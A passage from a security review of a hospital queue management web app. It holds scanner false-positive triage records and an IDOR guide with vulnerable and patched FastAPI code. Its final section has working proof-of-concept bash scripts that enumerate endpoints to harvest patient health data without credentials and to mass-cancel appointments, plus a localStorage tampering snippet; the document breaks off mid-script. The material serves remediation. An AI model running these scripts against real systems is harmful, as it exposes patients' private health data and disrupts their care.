  auth_required:    "false"
  upstream_guards:
    - "None"
  framework_protections:
    - "python-json-logger serializes newlines literally within JSON."

peril_score:
  prerequisites:    3
  entry_point:      3
  reliability:      0
  impact:           0
  likelihood:       0
  total:            6

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner assumes the logger utilizes a standard line-based plain-text format where executing a newline character creates a forged log event. The application writes all logs leveraging structured JSON. The injection payload is safely encoded inside the JSON `message` field value, neutering the attack.
  re_evaluation_trigger: |
    Reassess if the logging infrastructure changes from structured JSON files back to standard `.log` raw text files.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

## **CT-020-FP — Exposure of Patient Operations to Unrestricted Admin Roles (Admin Dashboard Stats)**

```
meta:
  finding_id:       "CT-020-FP"
  finding_title:    "Exposure of Patient Operations to Unrestricted Admin Roles (Admin Dashboard Stats)"
  tool:             "CognitivTrust"
  scan_date:        "2026-04-02"
  review_date:      "2026-04-02"
  reviewer:         "Security Analyst"
  status:           "CONFIRMED_FP"

location:
  files:
    - path:     "backend/routes/admin_routes.py"
      lines:    "14-43"
      snippet:  |
        @router.get('/stats', response_model=DashboardStats)
        def dashboard_stats(...):
  additional_files: []

reported:
  severity:         "low"
  category:         "info_disclosure"
  attack_path:      |
    Compromised admin queries statistics -> Discovers peak hospital operating times -> Selects optimal disruption window -> Initiates Denial of Service

reproduction:
  method:           "Checked return payload."
  result:           "Only high-level counts returned, e.g. `{ 'total_appointments': 45 }`."
  reproduced:       false

context:
  data_source:      "system_generated"
  auth_required:    "true"
  upstream_guards:
    - "Role Based Access Control: `require_role('admin')`"
  framework_protections:
    - "None"

peril_score:
  prerequisites:    1
  entry_point:      2
  reliability:      0
  impact:           0
  likelihood:       0
  total:            3

disqualifiers_applied:
  vulnerability_class_inapplicable: true

decision:
  classification:   "FALSE_POSITIVE"
  justification:    |
    The scanner evaluated exposing operational hospital capacity stats as a reconnaissance flaw. The endpoint correctly checks for Admin role membership. Since administrators possess these capabilities by design, querying simple operational counts introduces negligible new risk. Exploitation relies entirely on an existing complete admin compromise.
  re_evaluation_trigger: |
    Reassess if PII/Protected Health Information is leaked across this endpoint instead of mere aggregate counts.

signoff:
  reviewer_signature:   "SA / 2026-04-02"
```

# E.1

## **1\. What Is IDOR?**

Insecure Direct Object Reference (IDOR) is a class of access control vulnerability that occurs when an application exposes a reference to an internal implementation object (such as a database record ID, file path, or account number) and fails to verify that the requesting user is authorized to access that specific object.

### **Core Principle**

An endpoint is vulnerable to IDOR when it:

1. Accepts a user-controlled identifier (e.g., appointment\_id, doctor\_id, patient\_id) AND
2. Retrieves the corresponding resource from the database WITHOUT checking that the current user has permission to access that specific resource

### **IDOR vs. Missing Authentication**

| Issue | Description | Example in This App |
| :---- | :---- | :---- |
| **Missing Authentication** | No authentication at all — any anonymous user can access the endpoint | GET /api/doctors/{doctor\_id}/queue — no get\_current\_user dependency |
| **IDOR (Broken Object-Level Auth)** | Authenticated but no ownership/permission check on the specific object | POST /api/appointments/{appt\_id}/cancel — user is logged in but can cancel *any* appointment |
| **Broken Function-Level Auth** | Role check present but any user of that role can act on *any* object of that type | POST /api/doctors/{doctor\_id}/schedule — any doctor role can modify any doctor's schedule |

**HIPAA Relevance:** In a healthcare context, IDOR vulnerabilities lead to unauthorized disclosure of Protected Health Information (PHI), which constitutes a HIPAA breach regardless of whether patient data was actually exfiltrated. The exposure itself is the violation.

## **2\. IDOR Taxonomy for This Application**

The Hospital Queue Management System has **5 distinct IDOR patterns** identified across the backend codebase. They span three severity levels:

```
IDOR Vulnerability Map
───────────────────────────────────────────────────────
CRITICAL┃  No Auth at All     ┃  IDOR-01, IDOR-02
        ┃  (Anon access)      ┃  doctor_routes.py — Lines 38, 67
───────────────────────────────────────────────────────
HIGH   ┃  Auth, No Ownership ┃  IDOR-03
       ┃  (Any user = owner) ┃  appointment_routes.py — Line 133
───────────────────────────────────────────────────────
MEDIUM ┃  Role Check Only,   ┃  IDOR-04, IDOR-05
       ┃  No Object Scope    ┃  doctor_routes.py — Lines 91, 110
       ┃                     ┃  DoctorDashboard.jsx — Line 20
───────────────────────────────────────────────────────
```

### **Resources Exposed by IDOR**

| Resource | Sensitive Data Exposed | Applicable IDOR |
| :---- | :---- | :---- |
| Doctor Queue (/queue) | Patient full names, priority levels (EMERGENCY/URGENT), appointment IDs, check-in times | IDOR-01 |
| Today's Appointments (/appointments/today) | Full appointment records including all patient data | IDOR-02 |
| Appointment Cancel | Ability to cancel any patient's appointment | IDOR-03 |
| Doctor Schedule | Ability to corrupt any doctor's working hours | IDOR-04 |
| Doctor Dashboard | Cross-doctor appointment data via client-side ID swap | IDOR-05 |

## **3\. Confirmed IDOR Vulnerabilities in Codebase**

### **IDOR-01: Unauthenticated Doctor Queue Access**

| Attribute | Detail |
| :---- | :---- |
| **Severity** | Critical (P0) |
| **File** | backend/routes/doctor\_routes.py |
| **Line** | 38–64 |
| **Endpoint** | GET /api/doctors/{doctor\_id}/queue |
| **Attack Type** | Missing Authentication \+ IDOR via enumeration |
| **Data Exposed** | Patient names, priority levels, appointment IDs, queue positions |
| **HIPAA Impact** | Direct PHI disclosure — no authentication required |

#### **Vulnerable Code**

```
# doctor_routes.py — Lines 38–64
@router.get("/{doctor_id}/queue", response_model=List[AppointmentOut])
def doctor_queue(doctor_id: int, db: Session = Depends(get_db)):
    #                                 ^^^^^^^^^^^^^^^^^^^^^^^^
    # ❌ ONLY dependency is get_db — no authentication whatsoever
    today_start = datetime.now(timezone.utc).replace(hour=0, minute=0, second=0, microsecond=0)
    appts = (
        db.query(Appointment)
        .filter(
            Appointment.doctor_id == doctor_id,          # ← attacker-controlled
            Appointment.status.in_([
                AppointmentStatus.WAITING,
                AppointmentStatus.SCHEDULED,
                AppointmentStatus.IN_PROGRESS,
            ]),
            Appointment.scheduled_time >= today_start,
        )
        .order_by(Appointment.queue_position.asc().nulls_last())
        .all()
    )
    results = []
    for a in appts:
        patient = db.query(User).filter(User.id == a.patient_id).first()
        out = AppointmentOut.model_validate(a)
        out.patient_name = patient.full_name if patient else None  # ← PHI exposed
        results.append(out)
    return results
```

**Why This Is IDOR:** The function accepts an integer doctor\_id path parameter and returns the complete queue for that doctor, including all patient names and medical priority codes. An attacker can enumerate doctor\_id values starting from 1 and collect the entire hospital's patient activity without any credentials.

**Enumeration Attack:**

```
GET /api/doctors/1/queue  → 200 OK — Full patient queue for Doctor #1
GET /api/doctors/2/queue  → 200 OK — Full patient queue for Doctor #2
GET /api/doctors/3/queue  → 200 OK — Full patient queue for Doctor #3
... (no rate limiting, no auth, no limit)
```

### **IDOR-02: Unauthenticated Today's Appointments Access**

| Attribute | Detail |
| :---- | :---- |
| **Severity** | Critical (P0) |
| **File** | backend/routes/doctor\_routes.py |
| **Line** | 67–88 |
| **Endpoint** | GET /api/doctors/{doctor\_id}/appointments/today |
| **Attack Type** | Missing Authentication \+ IDOR via enumeration |
| **Data Exposed** | All appointment records including notes, check-in times, status, patient names |
| **HIPAA Impact** | Direct PHI disclosure — broader than queue endpoint |

#### **Vulnerable Code**

```
# doctor_routes.py — Lines 67–88
@router.get("/{doctor_id}/appointments/today", response_model=List[AppointmentOut])
def doctor_today(doctor_id: int, db: Session = Depends(get_db)):
    #                              ^^^^^^^^^^^^^^^^^^^^^^^^
    # ❌ No authentication — same pattern as IDOR-01
    today_start = datetime.now(timezone.utc).replace(hour=0, minute=0, second=0, microsecond=0)
    appts = (
        db.query(Appointment)
        .filter(
            Appointment.doctor_id == doctor_id,    # ← attacker-controlled
            Appointment.scheduled_time >= today_start,
            # ❌ No status filter — includes ALL statuses, more data than queue
        )
        .order_by(Appointment.scheduled_time.asc())
        .all()
    )
    results = []
    for a in appts:
        patient = db.query(User).filter(User.id == a.patient_id).first()
        out = AppointmentOut.model_validate(a)
        out.patient_name = patient.full_name if patient else None
        results.append(out)
    return results
```

**Why This Is Worse Than IDOR-01:** This endpoint has no status filter — it returns **all** appointments for that doctor today, including COMPLETED and CANCELLED ones. The AppointmentOut schema includes notes (patient-reported symptoms), check\_in\_time, start\_time, end\_time, making this a fuller medical record disclosure than the queue endpoint.

###

### **IDOR-03: Cancel Any Appointment Without Ownership Check**

| Attribute | Detail |
| :---- | :---- |
| **Severity** | High (P0) |
| **File** | backend/routes/appointment\_routes.py |
| **Line** | 133–147 |
| **Endpoint** | POST /api/appointments/{appt\_id}/cancel |
| **Attack Type** | IDOR via missing ownership check (authenticated) |
| **Data Exposed** | Ability to cancel any appointment; disruption of medical care |
| **HIPAA Impact** | Indirect — denial of service on appointment data; manipulation of medical records |

#### **Vulnerable Code**

```
# appointment_routes.py — Lines 133–147
@router.post("/{appt_id}/cancel", response_model=AppointmentOut)
async def cancel(
    appt_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),  # ✅ Auth present
):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")
    # ❌ NO ownership check here
    # Missing: if appt.patient_id != current_user.id and current_user.role == UserRole.PATIENT:
    #              raise HTTPException(403, "Not your appointment")
    appt.status = AppointmentStatus.CANCELLED
    db.commit()
    await _recalculate_queue(appt.doctor_id, db)
    return _enrich(appt, db)
```

**Contrast With Correct Pattern (check\_in endpoint):**

```
# appointment_routes.py — Lines 113–130
@router.post("/{appt_id}/check-in", response_model=AppointmentOut)
async def check_in(appt_id: int, db: Session = Depends(get_db),
                   current_user: User = Depends(get_current_user)):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")
    # ✅ CORRECT: Ownership check present
    if appt.patient_id != current_user.id and current_user.role == UserRole.PATIENT:
        raise HTTPException(403, "Not your appointment")
    appt.status = AppointmentStatus.WAITING
    ...
```

The check\_in endpoint on line 122 shows the **correct** pattern. The cancel endpoint is an exact copy of this handler structure but with the ownership check accidentally omitted. This is a common IDOR introduction pattern: copy-paste without carrying forward the authorization logic.

###

### **IDOR-04: Doctor Schedule Modification Without Ownership Check**

| Attribute | Detail |
| :---- | :---- |
| **Severity** | Medium (P1) |
| **File** | backend/routes/doctor\_routes.py |
| **Line** | 91–122 |
| **Endpoints** | POST /api/doctors/{doctor\_id}/schedule, PUT /api/doctors/{doctor\_id}/consultation-time |
| **Attack Type** | Broken Function-Level Authorization (role check without object-scope check) |
| **Data Exposed** | Ability for any doctor to modify any other doctor's schedule/consultation time |

#### **Vulnerable Code**

```
# doctor_routes.py — Lines 91–107
@router.post("/{doctor_id}/schedule")
def set_schedule(
    doctor_id: int,           # ← Attacker-controlled path parameter
    schedules: List[ScheduleCreate],
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),
    #                             ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
    # ✅ Checks role = doctor or admin
    # ❌ Does NOT verify: is current_user the doctor at doctor_id?
):
    db.query(DoctorSchedule).filter(DoctorSchedule.doctor_id == doctor_id).delete()
    # ^^^ Deletes ANY doctor's schedule, not just current user's
    for s in schedules:
        db.add(DoctorSchedule(doctor_id=doctor_id, ...))
    db.commit()

# doctor_routes.py — Lines 110–122
@router.put("/{doctor_id}/consultation-time")
def update_consultation_time(
    doctor_id: int,           # ← Same pattern
    avg_time: float,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),
    # ❌ Same missing ownership check
):
    doctor = db.query(Doctor).filter(Doctor.id == doctor_id).first()
    doctor.avg_consultation_time = avg_time  # ← Modifies any doctor's time
```

**Attack Scenario:** Doctor A (user\_id=5, doctor\_id=3) can send:

```
POST /api/doctors/7/schedule
Authorization: Bearer <Doctor_A_Token>
[{"day_of_week": 0, "start_time": "00:00", "end_time": "00:01"}]
```

This will delete Doctor B's (doctor\_id=7) entire schedule and replace it with a 1-minute Monday slot — effectively sabotaging their availability.

###

### **IDOR-05: Doctor Identity via Client-Controlled User ID**

| Attribute | Detail |
| :---- | :---- |
| **Severity** | Medium |
| **File** | frontend/src/pages/DoctorDashboard.jsx |
| **Line** | 15–24 |
| **Root Cause** | Trust in localStorage-sourced user.id for resource lookup |
| **Attack Type** | Client-side IDOR via untrusted state manipulation |
| **Data Exposed** | Ability to view another doctor's appointments by modifying localStorage.user.id |

#### **Vulnerable Code**

```
// DoctorDashboard.jsx — Lines 15–24
const loadData = async () => {
  const { data: doctors } = await api.get('/doctors');
  //       ↑ Fetches entire public doctor list

  const myDoc = doctors.find((d) => d.user_id === user.id);
  //                                               ^^^^^^^
  // ❌ user.id comes from localStorage (unauthenticated, client-controlled)
  // ❌ If user.id is tampered in DevTools, myDoc resolves to wrong doctor

  const { data: appts } = await api.get(`/doctors/${myDoc.id}/appointments/today`);
  //                                               ^^^^^^^^
  // This calls an unauthenticated endpoint (IDOR-02) for the resolved doctor_id
};
```

**Attack Scenario:**

```
// In browser DevTools Console:
const stored = JSON.parse(localStorage.getItem('user'));
stored.id = 2;  // ← Change to another doctor's user_id
localStorage.setItem('user', JSON.stringify(stored));
// → Page reload now shows Doctor #2's appointments
```

This IDOR is compounded by the fact that the backend endpoint it calls (IDOR-02) is also unauthenticated — making this a two-layer vulnerability.

##

## **4\. IDOR Patterns — Vulnerable vs. Secure Code Examples**

### **Pattern 1: Missing Authentication Dependency**

**Scenario:** Endpoint requires login to access, but authentication was never added.

#### **❌ Vulnerable Pattern**

```
# No authentication — any anonymous attacker can access
@router.get("/{doctor_id}/queue", response_model=List[AppointmentOut])
def doctor_queue(
    doctor_id: int,
    db: Session = Depends(get_db),
    # ← Missing: current_user: User = Depends(get_current_user)
):
    appts = db.query(Appointment).filter(Appointment.doctor_id == doctor_id).all()
    return appts  # PHI exposed to anyone
```

#### **✅ Secure Pattern**

```
# Authentication added as a FastAPI dependency — automatically enforced
@router.get("/{doctor_id}/queue", response_model=List[AppointmentOut])
def doctor_queue(
    doctor_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),   # ← Required auth
):
    # Now current_user is guaranteed to be a valid, authenticated user
    # Optionally: add role check if only certain roles should see queues
    if current_user.role not in (UserRole.DOCTOR, UserRole.ADMIN):
        raise HTTPException(403, "Only doctors and admins may view queues")

    appts = db.query(Appointment).filter(Appointment.doctor_id == doctor_id).all()
    return appts
```

**Key Fix:** Add current\_user: User \= Depends(get\_current\_user) as a function parameter. FastAPI automatically injects it and returns 401 if no valid token is present — no additional code required to enforce authentication at the HTTP layer.

###

### **Pattern 2: Missing Ownership Check After Authentication**

**Scenario:** User is authenticated but can access/modify resources that belong to other users.

#### **❌ Vulnerable Pattern**

```
# Authenticated but no ownership check — any user can cancel any appointment
@router.post("/{appt_id}/cancel", response_model=AppointmentOut)
async def cancel(
    appt_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),  # ✅ Auth present
):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")

    # ❌ Missing ownership check — falls straight through to mutation
    appt.status = AppointmentStatus.CANCELLED
    db.commit()
```

#### **✅ Secure Pattern**

```
# Ownership check enforced: patients can only cancel their own appointments
@router.post("/{appt_id}/cancel", response_model=AppointmentOut)
async def cancel(
    appt_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")

    # ✅ Ownership check: patients can only cancel their own appointments
    if current_user.role == UserRole.PATIENT and appt.patient_id != current_user.id:
        raise HTTPException(403, "You can only cancel your own appointments")

    # ✅ Role-based access: doctors/admins can cancel any appointment
    # (This is intentional — medical staff need operational override capability)

    appt.status = AppointmentStatus.CANCELLED
    db.commit()
    await _recalculate_queue(appt.doctor_id, db)
    return _enrich(appt, db)
```

**Three-Question Authorization Test:**

1. Is the user authenticated? (get\_current\_user handles this)
2. Does the user have the right **role** for this action? (role check)
3. Does the user have the right **ownership** of this specific resource? (ownership check)

All three must pass before the mutation executes.

###

### **Pattern 3: Role Check Without Resource Ownership Check**

**Scenario:** Role is validated, but the user of that role can access/modify objects they do not own.

#### **❌ Vulnerable Pattern**

```
# Doctor role is confirmed, but any doctor can modify any other doctor's schedule
@router.post("/{doctor_id}/schedule")
def set_schedule(
    doctor_id: int,                                             # ← Attacker-controlled
    schedules: List[ScheduleCreate],
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),
    # ↑ Only checks: is role = doctor or admin? Does NOT verify ownership of doctor_id
):
    db.query(DoctorSchedule).filter(DoctorSchedule.doctor_id == doctor_id).delete()
    # ← Deletes any doctor's schedule
```

#### **✅ Secure Pattern**

```
@router.post("/{doctor_id}/schedule")
def set_schedule(
    doctor_id: int,
    schedules: List[ScheduleCreate],
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),
):
    # ✅ For doctor role: verify they own this doctor profile
    if current_user.role == UserRole.DOCTOR:
        # Look up the doctor profile for the current user
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or my_doctor.id != doctor_id:
            raise HTTPException(403, "You can only modify your own schedule")

    # ✅ Admin bypass: admins can modify any doctor's schedule (operational need)
    # (No additional check needed for admin — require_role already confirmed admin)

    db.query(DoctorSchedule).filter(DoctorSchedule.doctor_id == doctor_id).delete()
    for s in schedules:
        db.add(DoctorSchedule(doctor_id=doctor_id, ...))
    db.commit()
    return {"message": "Schedule updated"}
```

**Pattern Summary:** After require\_role(), non-admin users must have their object ownership verified. Admins typically receive a broader scope by design.

###

### **Pattern 4: Client-Side ID Used for Resource Lookup**

**Scenario:** Frontend resolves which backend resource to request using an ID stored in untrusted client state (localStorage, URL params, etc.).

#### **❌ Vulnerable Pattern**

```
// DoctorDashboard.jsx
const loadData = async () => {
  const { data: doctors } = await api.get('/doctors');

  // ❌ user.id from localStorage — can be tampered with in DevTools
  const myDoc = doctors.find((d) => d.user_id === user.id);

  // ❌ Calls unauthenticated endpoint with potentially spoofed doctor_id
  const { data: appts } = await api.get(`/doctors/${myDoc.id}/appointments/today`);
};
```

#### **✅ Secure Pattern — Backend-Resolved Identity**

```
# Backend: Add a dedicated "me" endpoint that resolves doctor profile from JWT
@router.get("/me/profile", response_model=DoctorOut)
def my_doctor_profile(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    """Returns the doctor profile for the currently authenticated user."""
    doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
    if not doctor:
        raise HTTPException(404, "No doctor profile for this user")
    return _doctor_out(doctor, db)
```

```
// DoctorDashboard.jsx — Fixed
const loadData = async () => {
  // ✅ Backend resolves identity from JWT — not from localStorage
  const { data: myDoc } = await api.get('/doctors/me/profile');

  // ✅ myDoc.id is now backend-verified, not client-controlled
  const { data: appts } = await api.get(`/doctors/${myDoc.id}/appointments/today`);
};
```

**Core Rule:** The server — not the client — must be the source of truth for identity. Never use localStorage.user.id or URL parameters to determine which resource a user "is" accessing as their own.

###

### **Pattern 5: Mass Object Enumeration Without Scoping**

**Scenario:** An endpoint returns all objects of a type without filtering to the current user's scope, enabling an attacker to access others' data.

#### **❌ Vulnerable Pattern**

```
# Returns all appointments — no scope to current user
@router.get("/all", response_model=List[AppointmentOut])
def all_appointments(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    # ❌ No filter on patient_id / doctor ownership
    return db.query(Appointment).all()
```

#### **✅ Secure Pattern — Scope to Current User**

```
# Returns only appointments belonging to the current user
@router.get("/my", response_model=List[AppointmentOut])
def my_appointments(
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),
):
    # ✅ Filter by current user's ID — scope enforced at DB query level
    appts = (
        db.query(Appointment)
        .filter(Appointment.patient_id == current_user.id)   # Scope to owner
        .order_by(Appointment.scheduled_time.desc())
        .all()
    )
    return [_enrich(a, db) for a in appts]
```

**Note:** This pattern (GET /api/appointments/my) is already correctly implemented in appointment\_routes.py at line 99\. It demonstrates the correct approach and should serve as the reference model for all user-scoped list endpoints.

## **5\. Authorization Check Framework**

Every endpoint in the application should be evaluated against the following three-tier check framework before being considered secure.

### **Tier 1: Authentication Gate**

**Question:** Is the user logged in with a valid, unexpired token?

```
# Implementation: Add this dependency to any endpoint requiring login
current_user: User = Depends(get_current_user)

# get_current_user (auth.py) automatically:
# 1. Extracts the Bearer token from Authorization header
# 2. Decodes and validates the JWT signature
# 3. Checks token expiry
# 4. Looks up the user in the database
# 5. Returns the User object — or raises 401 if any step fails
```

**Applicable To:** All endpoints except explicitly public ones (e.g., GET /api/doctors/ for directory listing).

###

### **Tier 2: Role Gate**

**Question:** Does the user have the right role to perform this type of action?

```
# Implementation: require_role() from auth.py
current_user: User = Depends(require_role("admin"))      # Admin only
current_user: User = Depends(require_role("doctor", "admin"))  # Doctor or admin
current_user: User = Depends(get_current_user)           # Any authenticated user

# require_role() (auth.py Lines 57–62) calls get_current_user first,
# then checks current_user.role.value is in the allowed roles list.
# Raises 403 if role is insufficient.
```

**Applicable To:** Endpoints where only certain roles have functional access (admin management, doctor-only operations).

### **Tier 3: Ownership Gate**

**Question:** Does the user have permission to access/modify this **specific resource instance**?

```
# Implementation: Inline check after resource retrieval
# PATTERN A: Patient can only access their own resource
if current_user.role == UserRole.PATIENT and resource.patient_id != current_user.id:
    raise HTTPException(403, "You do not have access to this resource")

# PATTERN B: Doctor can only modify their own profile objects
if current_user.role == UserRole.DOCTOR:
    my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
    if not my_doctor or my_doctor.id != path_doctor_id:
        raise HTTPException(403, "You can only modify your own resources")

# PATTERN C: Admin bypasses ownership (full scope by design)
# No additional check needed — already granted by Tier 2
```

**Applicable To:** All endpoints where a specific resource ID appears in the URL path or request body.

### **Decision Matrix**

This table shows which tiers are required for each endpoint type:

| Endpoint Type | Tier 1 Auth | Tier 2 Role | Tier 3 Ownership |
| :---- | :---- | :---- | :---- |
| Public directory (doctor list) | ❌ Optional | ❌ Not needed | ❌ Not needed |
| Patient self-service (view own appts) | ✅ Required | ❌ Not needed | ✅ Required (patient\_id check) |
| Patient mutating own resource (check-in) | ✅ Required | ❌ Not needed | ✅ Required (patient\_id check) |
| Doctor viewing their queue | ✅ Required | ✅ Required (doctor) | ✅ Required (doctor\_id \== my profile) |
| Doctor modifying own schedule | ✅ Required | ✅ Required (doctor) | ✅ Required (doctor\_id \== my profile) |
| Admin managing all users | ✅ Required | ✅ Required (admin) | ❌ Not needed (full scope) |
| Admin managing any doctor | ✅ Required | ✅ Required (admin) | ❌ Not needed (full scope) |

## **6\. Secure Implementation Reference**

### **Complete Secured doctor\_routes.py**

```
# ✅ SECURE VERSION — All IDOR vulnerabilities patched

@router.get("/{doctor_id}/queue", response_model=List[AppointmentOut])
def doctor_queue(
    doctor_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),  # ✅ Tier 1: Auth required
):
    # ✅ Tier 2 + 3: Doctors see their own queue; admins see any; patients blocked
    if current_user.role == UserRole.PATIENT:
        raise HTTPException(403, "Patients cannot view the provider queue directly")

    if current_user.role == UserRole.DOCTOR:
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or my_doctor.id != doctor_id:
            raise HTTPException(403, "You can only view your own queue")
    # ADMIN: no restriction — falls through

    today_start = datetime.now(timezone.utc).replace(hour=0, minute=0, second=0, microsecond=0)
    appts = (
        db.query(Appointment)
        .filter(
            Appointment.doctor_id == doctor_id,
            Appointment.status.in_([
                AppointmentStatus.WAITING,
                AppointmentStatus.SCHEDULED,
                AppointmentStatus.IN_PROGRESS,
            ]),
            Appointment.scheduled_time >= today_start,
        )
        .order_by(Appointment.queue_position.asc().nulls_last())
        .all()
    )
    results = []
    for a in appts:
        patient = db.query(User).filter(User.id == a.patient_id).first()
        out = AppointmentOut.model_validate(a)
        out.patient_name = patient.full_name if patient else None
        results.append(out)
    return results


@router.get("/{doctor_id}/appointments/today", response_model=List[AppointmentOut])
def doctor_today(
    doctor_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),  # ✅ Tier 1: Auth required
):
    # ✅ Same ownership logic as queue endpoint
    if current_user.role == UserRole.PATIENT:
        raise HTTPException(403, "Access denied")

    if current_user.role == UserRole.DOCTOR:
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or my_doctor.id != doctor_id:
            raise HTTPException(403, "You can only view your own appointments")

    today_start = datetime.now(timezone.utc).replace(hour=0, minute=0, second=0, microsecond=0)
    appts = (
        db.query(Appointment)
        .filter(
            Appointment.doctor_id == doctor_id,
            Appointment.scheduled_time >= today_start,
        )
        .order_by(Appointment.scheduled_time.asc())
        .all()
    )
    results = []
    for a in appts:
        patient = db.query(User).filter(User.id == a.patient_id).first()
        out = AppointmentOut.model_validate(a)
        out.patient_name = patient.full_name if patient else None
        results.append(out)
    return results


@router.post("/{doctor_id}/schedule")
def set_schedule(
    doctor_id: int,
    schedules: List[ScheduleCreate],
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),  # ✅ Tier 1 + 2
):
    # ✅ Tier 3: Doctors can only modify their own schedule
    if current_user.role == UserRole.DOCTOR:
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or my_doctor.id != doctor_id:
            raise HTTPException(403, "You can only modify your own schedule")

    db.query(DoctorSchedule).filter(DoctorSchedule.doctor_id == doctor_id).delete()
    for s in schedules:
        db.add(DoctorSchedule(doctor_id=doctor_id, day_of_week=s.day_of_week,
                              start_time=s.start_time, end_time=s.end_time))
    db.commit()
    return {"message": "Schedule updated"}


@router.put("/{doctor_id}/consultation-time")
def update_consultation_time(
    doctor_id: int,
    avg_time: float,
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor", "admin")),
):
    # ✅ Tier 3: Same ownership check
    if current_user.role == UserRole.DOCTOR:
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or my_doctor.id != doctor_id:
            raise HTTPException(403, "You can only update your own consultation time")

    doctor = db.query(Doctor).filter(Doctor.id == doctor_id).first()
    if not doctor:
        raise HTTPException(404, "Doctor not found")
    doctor.avg_consultation_time = avg_time
    db.commit()
    return {"message": "Consultation time updated"}
```

### **Complete Secured appointment\_routes.py (Cancel Endpoint)**

```
# ✅ SECURE VERSION — Cancel endpoint with proper ownership check

@router.post("/{appt_id}/cancel", response_model=AppointmentOut)
async def cancel(
    appt_id: int,
    db: Session = Depends(get_db),
    current_user: User = Depends(get_current_user),  # ✅ Tier 1: Auth required
):
    appt = db.query(Appointment).filter(Appointment.id == appt_id).first()
    if not appt:
        raise HTTPException(404, "Appointment not found")

    # ✅ Tier 3: Ownership check
    if current_user.role == UserRole.PATIENT:
        # Patients can only cancel their own appointments
        if appt.patient_id != current_user.id:
            raise HTTPException(403, "You can only cancel your own appointments")
    elif current_user.role == UserRole.DOCTOR:
        # Doctors can only cancel appointments assigned to them
        my_doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
        if not my_doctor or appt.doctor_id != my_doctor.id:
            raise HTTPException(403, "You can only cancel appointments in your queue")
    # ADMIN: can cancel any appointment — falls through

    appt.status = AppointmentStatus.CANCELLED
    db.commit()
    await _recalculate_queue(appt.doctor_id, db)
    return _enrich(appt, db)
```

### **Backend-Resolved Doctor Identity Endpoint (Fixes IDOR-05)**

```
# Add to doctor_routes.py — resolves doctor profile from JWT, not client state

@router.get("/me/profile", response_model=DoctorOut)
def my_doctor_profile(
    db: Session = Depends(get_db),
    current_user: User = Depends(require_role("doctor")),  # Only doctors have profiles
):
    """
    Returns the Doctor profile for the currently authenticated user.
    The doctor_id is resolved server-side from the JWT claim — never from client state.
    """
    doctor = db.query(Doctor).filter(Doctor.user_id == current_user.id).first()
    if not doctor:
        raise HTTPException(404, "No doctor profile associated with this account")
    return _doctor_out(doctor, db)
```

##

## **7\. Attack Proof-of-Concept Examples**

These PoC examples demonstrate how each IDOR vulnerability is exploited. **All confirmed exploitable against the current codebase.**

### **PoC 1: Anonymous Queue Harvest (IDOR-01 \+ IDOR-02)**

```
#!/bin/bash
# Harvest all patient data from the hospital — NO credentials required

echo "[*] Starting anonymous IDOR harvest..."

for doctor_id in $(seq 1 20); do
  echo "[+] Harvesting Doctor #${doctor_id}"

  # No Authorization header — completely unauthenticated
  curl -s "http://localhost:8000/api/doctors/${doctor_id}/queue" | \
    python3 -c "import sys,json; [print(f'  {a[\"patient_name\"]} | {a[\"priority\"]} | pos:{a[\"queue_position\"]}') for a in json.load(sys.stdin) if a]" \
    2>/dev/null

  curl -s "http://localhost:8000/api/doctors/${doctor_id}/appointments/today" | \
    python3 -c "import sys,json; [print(f'  {a[\"patient_name\"]} | {a[\"status\"]} | notes:{a[\"notes\"]}') for a in json.load(sys.stdin) if a]" \
    2>/dev/null
done

echo "[*] Harvest complete — all patient PHI collected without credentials."
```

**Expected Output:**

```
[+] Harvesting Doctor #1
  Jane Smith | emergency | pos:1
  Bob Johnson | normal | pos:2
  Alice Brown | urgent | pos:3
[+] Harvesting Doctor #2
  ... (continues for all doctors)
```

### **PoC 2: Mass Appointment Cancellation (IDOR-03)**

```
#!/bin/bash
# Cancel all appointments in the hospital using a regular patient account
# Only requires: any valid patient JWT token

TOKEN="<any_valid_patient_jwt>"

echo "[*] Cancelling all appointments..."

# Enumerate appointment IDs (integers starting from 1)
for appt_id in $(seq 1 100); do
  RESULT=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "http://localhost:8000/api/appointments/${appt_id}/cancel" \
    -H "Authorization: Bearer ${TOKEN}")

  if [ "$RESULT" = "200" ]; then
